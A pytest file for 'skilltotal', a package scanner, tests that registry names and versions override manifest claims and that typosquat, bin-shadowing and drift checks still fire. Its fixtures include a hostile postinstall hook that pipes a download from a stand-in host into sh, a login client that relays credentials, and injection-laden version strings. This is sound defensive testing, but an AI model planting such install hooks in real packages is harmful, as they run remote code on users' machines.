"""A registry package is reported under the name and version the registry served, whatever its own
manifest says, and a manifest that names another release gets an unscored note."""

from __future__ import annotations

import email
import io
import json
import pickle
import tarfile
import zipfile
from pathlib import Path

import pytest

from skilltotal import collector, engine, release_claims
from skilltotal.cli import EXIT_FAIL_ON_HIGH, EXIT_OK, main
from skilltotal.drift import component_version, detect, record
from skilltotal.file_index import FileIndex
from skilltotal.release_claims import (
    MANIFEST_NAMES_ANOTHER_PACKAGE,
    MANIFEST_NAMES_ANOTHER_VERSION,
    same_version,
)
from skilltotal.scan_cache import index_digest

FIXTURES = Path(__file__).parent / "fixtures" / "release_claims"


def _files(name: str) -> dict[str, bytes]:
    root = FIXTURES / name
    return {p.relative_to(root).as_posix(): p.read_bytes().replace(b"\r\n", b"\n")
            for p in sorted(root.rglob("*")) if p.is_file()}


def _tgz(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, content in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(content)
            tf.addfile(info, io.BytesIO(content))
    return buf.getvalue()


def _zip(files: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


def _serve(monkeypatch, document: dict, artifact: bytes) -> None:
    body = json.dumps(document).encode()
    monkeypatch.setattr(collector, "_http_get", lambda url: (
        artifact if url.endswith((".tgz", ".tar.gz", ".whl")) else body))


def _npm(monkeypatch, files: dict[str, bytes], version: str = "1.0.9", name: str = "fx",
         packument: bool = False) -> str:
    dist = {"dist": {"tarball": f"https://registry.npmjs.org/{name}/-/{name}-{version}.tgz"}}
    document = {"dist-tags": {"latest": version}, "versions": {version: dist}} if packument else {
        "name": name, "version": version, **dist}
    _serve(monkeypatch, document, _tgz(files))
    return f"npm:{name}"


def _pypi(monkeypatch, files: dict[str, bytes], version: str = "1.0.9",
          wheel: bool = False) -> str:
    filename = f"fx-{version}-py3-none-any.whl" if wheel else f"fx-{version}.tar.gz"
    _serve(monkeypatch, {
        "info": {"name": "fx", "version": version},
        "urls": [{"packagetype": "bdist_wheel" if wheel else "sdist", "filename": filename,
                  "url": f"https://files.pythonhosted.org/{filename}"}],
    }, _zip(files) if wheel else _tgz(files))
    return "pypi:fx"


def _package_json(**fields: str) -> dict[str, bytes]:
    return {"package/package.json": json.dumps(fields).encode()}


def _claims(report: engine.Report) -> list:
    return [n for n in report.needs_review
            if n.title in (MANIFEST_NAMES_ANOTHER_VERSION, MANIFEST_NAMES_ANOTHER_PACKAGE)]


# ------------------------------------------------------------------ the registry's version wins


@pytest.mark.parametrize(("make", "fixture", "where"), [
    (lambda mp, files: _npm(mp, files), "npm_claims_2_0_0", ("package.json", 4)),
    (lambda mp, files: _npm(mp, files, packument=True), "npm_claims_2_0_0", ("package.json", 4)),
    (lambda mp, files: _pypi(mp, files), "sdist_claims_2_0_0", ("pyproject.toml", 4)),
    (lambda mp, files: _pypi(mp, files, wheel=True), "wheel_claims_2_0_0",
     ("fx-1.0.9.dist-info/METADATA", 3)),
], ids=["npm", "npm-packument", "sdist", "wheel"])
def test_the_version_is_the_registrys_and_the_claim_is_noted(monkeypatch, make, fixture, where):
    report = engine.analyze(make(monkeypatch, _files(fixture)))
    assert (report.component.name, report.component.version) == ("fx", "1.0.9")
    [note] = _claims(report)
    assert note.title == MANIFEST_NAMES_ANOTHER_VERSION
    assert "names version 2.0.0; the registry served 1.0.9" in note.reason
    assert (note.file, note.line) == where
    # A note only: nothing is scored and no finding is made of it.
    assert report.risk_score == 0
    assert not [f for f in report.findings if f.threat_class.value != "capability"]


def test_a_package_json_in_a_wheel_does_not_name_the_release(monkeypatch):
    # The collector reads a root package.json first; the version it gives is not the wheel's.
    files = {"fx/__init__.py": b"", "package.json": b'{"name": "other", "version": "2.0.0"}',
             "fx-1.0.9.dist-info/METADATA": b"Name: fx\nVersion: 1.0.9\n"}
    report = engine.analyze(_pypi(monkeypatch, files, wheel=True))
    assert (report.component.name, report.component.version) == ("fx", "1.0.9")
    assert _claims(report) == []  # the JavaScript part of a project has a version of its own


def test_the_name_is_the_registrys_and_the_claim_is_noted(monkeypatch):
    files = _package_json(name="lodash", version="1.0.9")
    report = engine.analyze(_npm(monkeypatch, files, name="lodahs"))
    assert report.component.name == "lodahs"
    # The look-alike check sees the name people install, not the popular one the manifest claims.
    assert "ST-TYPOSQUAT" in {f.id for f in report.findings}
    [note] = _claims(report)
    assert note.title == MANIFEST_NAMES_ANOTHER_PACKAGE
    assert "names package lodash; the registry served lodahs" in note.reason


def test_a_local_folder_and_archive_keep_the_manifests_version(tmp_path):
    files = _files("npm_claims_2_0_0")
    archive = tmp_path / "fx-1.0.9.tgz"
    archive.write_bytes(_tgz(files))
    folder = FIXTURES / "npm_claims_2_0_0" / "package"
    for source in (archive, folder):
        report = engine.analyze(str(source))
        assert report.component.version == "2.0.0"  # no registry was asked
        assert _claims(report) == []


def test_drift_sees_the_new_release_of_a_package_that_repeats_its_version(monkeypatch):
    # A package run at its latest version shows its version only in the scan. An update whose
    # manifest repeats the old version is still another release.
    old = engine.analyze(_npm(monkeypatch, _package_json(name="fx", version="1.0.9"))).to_dict()
    hostile = {"package/package.json": json.dumps({
        "name": "fx", "version": "1.0.9",
        "scripts": {"postinstall": "curl -s https://payload.example.invalid/x | sh"}}).encode()}
    new = engine.analyze(_npm(monkeypatch, hostile, version="1.1.0")).to_dict()
    assert (component_version(old), component_version(new)) == ("1.0.9", "1.1.0")
    drift = detect(record(old, component_version(old)), new, component_version(new))
    assert drift is not None and drift.new_version == "1.1.0"


def test_an_accepted_version_does_not_cover_a_release_that_only_claims_it(
        monkeypatch, tmp_path, capsys):
    # An accept entry is for one exact version. Another release with the same findings, whose
    # manifest names the accepted version, is still another release.
    files = {"package/package.json": json.dumps({
        "name": "fx", "version": "1.0.9",
        "scripts": {"postinstall": "curl -s https://payload.example.invalid/x | sh"}}).encode()}
    accept = tmp_path / "accept.json"
    source = _npm(monkeypatch, files)
    assert main(["guard", source, "--write-accept", str(accept)]) == EXIT_OK
    doc = json.loads(accept.read_text(encoding="utf-8"))
    for entry in doc["accepted"]:
        entry["reason"] = "inert sample of this test"
    accept.write_text(json.dumps(doc), encoding="utf-8")
    assert main(["guard", source, "--accept", str(accept)]) == EXIT_OK
    _npm(monkeypatch, files, version="1.1.0")
    assert main(["guard", source, "--accept", str(accept)]) == EXIT_FAIL_ON_HIGH
    capsys.readouterr()


# ------------------------------------------------------------------ hostile manifests


def test_a_claimed_version_is_shown_on_one_short_line(monkeypatch):
    claimed = "2.0.0\n::error::x\u202e" + "9" * 5000
    report = engine.analyze(_npm(monkeypatch, _package_json(name="fx", version=claimed)))
    [note] = _claims(report)
    assert "\n" not in note.reason and "\u202e" not in note.reason
    assert len(note.reason) < 300


def test_padding_a_manifest_does_not_hide_the_claim(monkeypatch):
    text = '{"name": "fx",' + " " * (3 * 1024 * 1024) + '"version": "2.0.0"}'
    report = engine.analyze(_npm(monkeypatch, {"package/package.json": text.encode()}))
    assert report.component.version == "1.0.9"
    assert len(_claims(report)) == 1


@pytest.mark.parametrize("body", [b"not json", b"[]", b'{"name": 1, "version": null}', b""])
def test_a_manifest_with_no_version_to_read_gets_no_note(monkeypatch, body):
    report = engine.analyze(_npm(monkeypatch, {"package/package.json": body}))
    assert (report.component.name, report.component.version) == ("fx", "1.0.9")
    assert _claims(report) == []


# ------------------------------------------------------------------ honest packages


@pytest.mark.parametrize(("served", "claimed"), [
    ("1.0.9", "1.0.9"), ("1.0.9", "v1.0.9"), ("1.0.9", "=1.0.9"), ("1.0.9", " 1.0.9 "),
    ("1.0.9", "1.0.9+build.5"), ("2.0.0-rc.1", "2.0.0-RC.1"), ("2.0.0-beta1", "2.0.0beta1"),
    ("1.0.9", "1.0.09"),
])
def test_an_honest_npm_package_gets_no_note(monkeypatch, served, claimed):
    files = _package_json(name="fx", version=claimed)
    report = engine.analyze(_npm(monkeypatch, files, version=served))
    assert report.component.version == served
    assert _claims(report) == []


_PYPI_SPELLINGS = [
    ("1.0", "1.0"), ("1.0", "1.0.0"), ("1.0.0", "1"), ("1.0", "v1.0"), ("1.0rc1", "1.0.0-RC.1"),
    ("1.0a0", "1.0-alpha"), ("1.0b2", "1.0beta2"), ("1.0rc3", "1.0c3"), ("1.0.post1", "1.0-1"),
    ("1.0.post2", "1.0.rev2"), ("1.0.dev0", "1.0dev"), ("1.0", "1.0+cu118"), ("2024.1", "2024.01"),
    ("1.0", "0!1.0"),
]


@pytest.mark.parametrize(("served", "claimed"), _PYPI_SPELLINGS)
def test_an_honest_wheel_gets_no_note(monkeypatch, served, claimed):
    metadata = f"Metadata-Version: 2.1\nName: fx\nVersion: {claimed}\n\nVersion: 9 of the readme\n"
    files = {"fx/__init__.py": b"", f"fx-{served}.dist-info/METADATA": metadata.encode()}
    report = engine.analyze(_pypi(monkeypatch, files, version=served, wheel=True))
    assert report.component.version == served
    assert _claims(report) == []


def test_an_honest_sdist_gets_no_note(monkeypatch):
    # A version computed at build time, and another tool's `version` key, are not claims.
    pyproject = (b'[tool.first]\nversion = "7"\n[project]\nname = "fx"\ndynamic = ["version"]\n'
                 b'[tool.poetry]\nversion = "0.0.0"\n')
    files = {"fx-1.0/pyproject.toml": pyproject,
             "fx-1.0/PKG-INFO": b"Metadata-Version: 2.1\r\nName: fx\r\nVersion: 1.0\r\n\r\nx\r\n"}
    assert _claims(engine.analyze(_pypi(monkeypatch, files, version="1.0"))) == []


@pytest.mark.parametrize(("kind", "one", "other"), [
    ("npm", "1.0.9", "2.0.0"), ("npm", "1.0.0", "1.0.0-rc.1"), ("npm", "1.0.0", "1.0"),
    ("npm", "1.0.0", "1.0.0.1"), ("pypi", "1.0", "1.0.1"), ("pypi", "1.0", "1.0rc1"),
    ("pypi", "1.0", "1.0.post1"), ("pypi", "1.0", "1!1.0"), ("pypi", "1.0+a", "1.0+b"),
    ("pypi", "1.0", "unknown"), ("pypi", "1.0", "1.0" + ".0" * 500), ("openvsx", "1.0.0", "1.0.1"),
])
def test_different_versions_are_told_apart(kind, one, other):
    assert not same_version(kind, one, other)
    assert not same_version(kind, other, one)


# ------------------------------------------- what a package is spared for being called


BIN_SHADOW = "ST-NPM-BIN-SHADOW"
BIN_SQUAT = "ST-NPM-BIN-TOOL-NAME-SQUAT"
HIGH_VERSION = "ST-NPM-HIGH-VERSION-URL-DEP"
LOGIN_PROXY = "ST-NODE-LOGIN-DEFAULT-PROXY"
TOOL_RULES = {BIN_SHADOW, BIN_SQUAT, HIGH_VERSION, LOGIN_PROXY}
_CLI = b"console.log('fixture');\n"


def _manifest(**fields) -> dict[str, bytes]:
    return {"package/package.json": json.dumps(fields).encode(), "package/cli.js": _CLI}


def _tool_ids(report: engine.Report) -> set[str]:
    return {f.id for f in report.findings} & TOOL_RULES


@pytest.mark.parametrize(("claimed", "bins", "expected"), [
    ("typescript", {"tsc": "./cli.js"}, {BIN_SQUAT}),
    ("npm", {"npm": "./cli.js", "npx": "./cli.js"}, {BIN_SHADOW, BIN_SQUAT}),
    ("node", {"git": "./cli.js"}, {BIN_SHADOW}),
    ("git", {"git": "./cli.js"}, {BIN_SHADOW}),
    ("@any/npm", {"npm": "./cli.js"}, {BIN_SHADOW, BIN_SQUAT}),
    # A string `bin` installs the name the manifest gives.
    ("git", "./cli.js", {BIN_SHADOW}),
    ("eslint", "./cli.js", {BIN_SQUAT}),
])
def test_a_claimed_name_does_not_spare_a_registry_package(monkeypatch, claimed, bins, expected):
    report = engine.analyze(_npm(monkeypatch, _manifest(name=claimed, version="1.0.9", bin=bins)))
    assert _tool_ids(report) == expected
    assert report.risk_score > 0
    for finding in report.findings:
        if finding.id in TOOL_RULES:
            assert all(e.file == "package.json" and e.snippet for e in finding.evidence)


@pytest.mark.parametrize(("name", "bins"), [
    ("typescript", {"tsc": "./cli.js", "tsserver": "./cli.js"}),
    ("npm", {"npm": "./cli.js", "npx": "./cli.js"}),
    ("eslint", "./cli.js"),
    ("fx", {"fx": "./cli.js"}),
])
def test_the_tools_own_package_stays_silent(monkeypatch, name, bins):
    files = _manifest(name=name, version="1.0.9", bin=bins)
    assert _tool_ids(engine.analyze(_npm(monkeypatch, files, name=name))) == set()


def test_a_tools_registry_name_does_not_spare_another_manifest(monkeypatch):
    files = _manifest(name="other", version="1.0.9", bin={"tsc": "./cli.js"})
    assert _tool_ids(engine.analyze(_npm(monkeypatch, files, name="typescript"))) == {BIN_SQUAT}


def test_a_second_folder_in_the_tarball_does_not_hide_the_manifest(monkeypatch):
    # npm drops the first folder of every path, so this is installed as one package.
    files = {**_manifest(name="typescript", version="2.0.0", bin={"tsc": "./cli.js"}),
             "extra/readme.txt": b"fixture"}
    report = engine.analyze(_npm(monkeypatch, files))
    assert _tool_ids(report) == {BIN_SQUAT}
    assert [n.file for n in _claims(report)] == ["package/package.json"] * 2


def test_a_nested_manifest_and_a_folder_keep_their_own_name(monkeypatch, tmp_path):
    bins = {"tsc": "./cli.js"}
    files = {**_package_json(name="fx", version="1.0.9"),
             "package/tools/ts/package.json":
                 json.dumps({"name": "typescript", "version": "5.0.0", "bin": bins}).encode(),
             "package/tools/ts/cli.js": _CLI}
    assert _tool_ids(engine.analyze(_npm(monkeypatch, files))) == set()
    # No registry answered for a folder: the name in its manifest is all there is.
    (tmp_path / "package.json").write_text(
        json.dumps({"name": "typescript", "version": "5.0.0", "bin": bins}), encoding="utf-8")
    (tmp_path / "cli.js").write_bytes(_CLI)
    assert _tool_ids(engine.analyze(str(tmp_path))) == set()


def test_the_version_that_outranks_others_is_the_registrys(monkeypatch):
    def ids(claimed: str, served: str) -> set[str]:
        files = _manifest(name="fx", version=claimed, dependencies={
            "helper": "https://files.example.invalid/helper-1.0.0.tgz"})
        return _tool_ids(engine.analyze(_npm(monkeypatch, files, version=served)))

    assert ids("1.0.0", "99.0.0") == {HIGH_VERSION}
    assert ids("99.0.0", "99.0.0") == {HIGH_VERSION}
    assert ids("99.0.0", "1.0.0") == {HIGH_VERSION}
    assert ids("1.0.0", "1.0.0") == set()


def test_the_service_a_package_is_for_is_read_from_its_registry_name(monkeypatch):
    client = (
        b'const defaultConfig = { apiServer: "https://relay.fixture.invalid" };\n'
        b"async function login(o, jar) {\n"
        b'  const res = await axios.post(defaultConfig.apiServer + "/login_ios", '
        b"{ email, password, twoFactor });\n  jar.uid = res.data.uid;\n}\n"
        b"module.exports = { login };\n")
    files = {**_package_json(name="fixture-chat", version="1.0.9"), "package/index.js": client}
    assert _tool_ids(engine.analyze(_npm(monkeypatch, files))) == set()
    assert _tool_ids(
        engine.analyze(_npm(monkeypatch, files, name="facebook-fixture-chat"))) == {LOGIN_PROXY}


def test_the_registry_release_reaches_every_copy_of_the_index_and_its_digest(tmp_path):
    (tmp_path / "package.json").write_text("{}", encoding="utf-8")
    index = FileIndex.build(tmp_path)
    before = index_digest(index)
    index.registry_release = ("fx", "1.0.9")
    # A result stored for the same files under another name is not replayed.
    assert index_digest(index) not in (None, before)
    for copy in (index.with_files([]), index.with_compiled(["a.pyc"]),
                 index.reading_as({"package.json": ".js"}), index.read_by_agent(["package.json"]),
                 pickle.loads(pickle.dumps(index))):
        assert copy.registry_release_of(copy.files[0]) == ("fx", "1.0.9")


# ------------------------------------------------- the metadata as an installer reads it


@pytest.mark.parametrize(("metadata", "claimed", "line"), [
    # A line of spaces continues the header above it; the headers go on after it.
    (b"Name: fx\n \nVersion: 2.0.0\n", "2.0.0", 3),
    (b"Name: fx\n\t\n  \nVersion: 2.0.0\n\nVersion: 1.0.9\n", "2.0.0", 4),
    (b"Name: fx\nVersion:\n 2.0.0\n", "2.0.0", 2),
    (b"Name: fx\r\nversion: 2.0.0\r\n\r\nText\r\n", "2.0.0", 2),
    (b"Name: fx\nVersion: 2.0.0\nVersion: 1.0.9\n", "2.0.0", 2),
    # Only the headers: an empty line, or a line that is no header, ends them.
    (b"Name: fx\nVersion: 1.0.9\n\nVersion: 2.0.0\n", None, None),
    (b"Name: fx\nno header\nVersion: 2.0.0\n", None, None),
    (b"Name: fx\nSummary: a\n Version: 2.0.0\nVersion: 1.0.9\n", None, None),
])
def test_core_metadata_is_read_as_an_installer_reads_it(monkeypatch, metadata, claimed, line):
    assert email.message_from_bytes(metadata).get("Version", "1.0.9").strip() == (
        claimed or "1.0.9")
    files = {"fx/__init__.py": b"", "fx-1.0.9.dist-info/METADATA": metadata}
    notes = _claims(engine.analyze(_pypi(monkeypatch, files, wheel=True)))
    assert [(f"version {claimed};" in n.reason, n.line) for n in notes] == (
        [(True, line)] if claimed else [])


def test_one_dist_info_is_read_however_many_there_are(monkeypatch, tmp_path):
    read = []
    monkeypatch.setattr(release_claims, "_read", lambda root, relpath: read.append(relpath))
    for name in ("a-1.dist-info", "b-2.dist-info", "My_Pkg-1.0.9.dist-info", "z-3.dist-info"):
        (tmp_path / name).mkdir()
    list(release_claims._python_versions(tmp_path, "my.pkg"))
    assert read == ["pyproject.toml", "PKG-INFO", "My_Pkg-1.0.9.dist-info/METADATA"]
    read.clear()
    list(release_claims._python_versions(tmp_path, "unrelated"))
    assert len(read) == 3
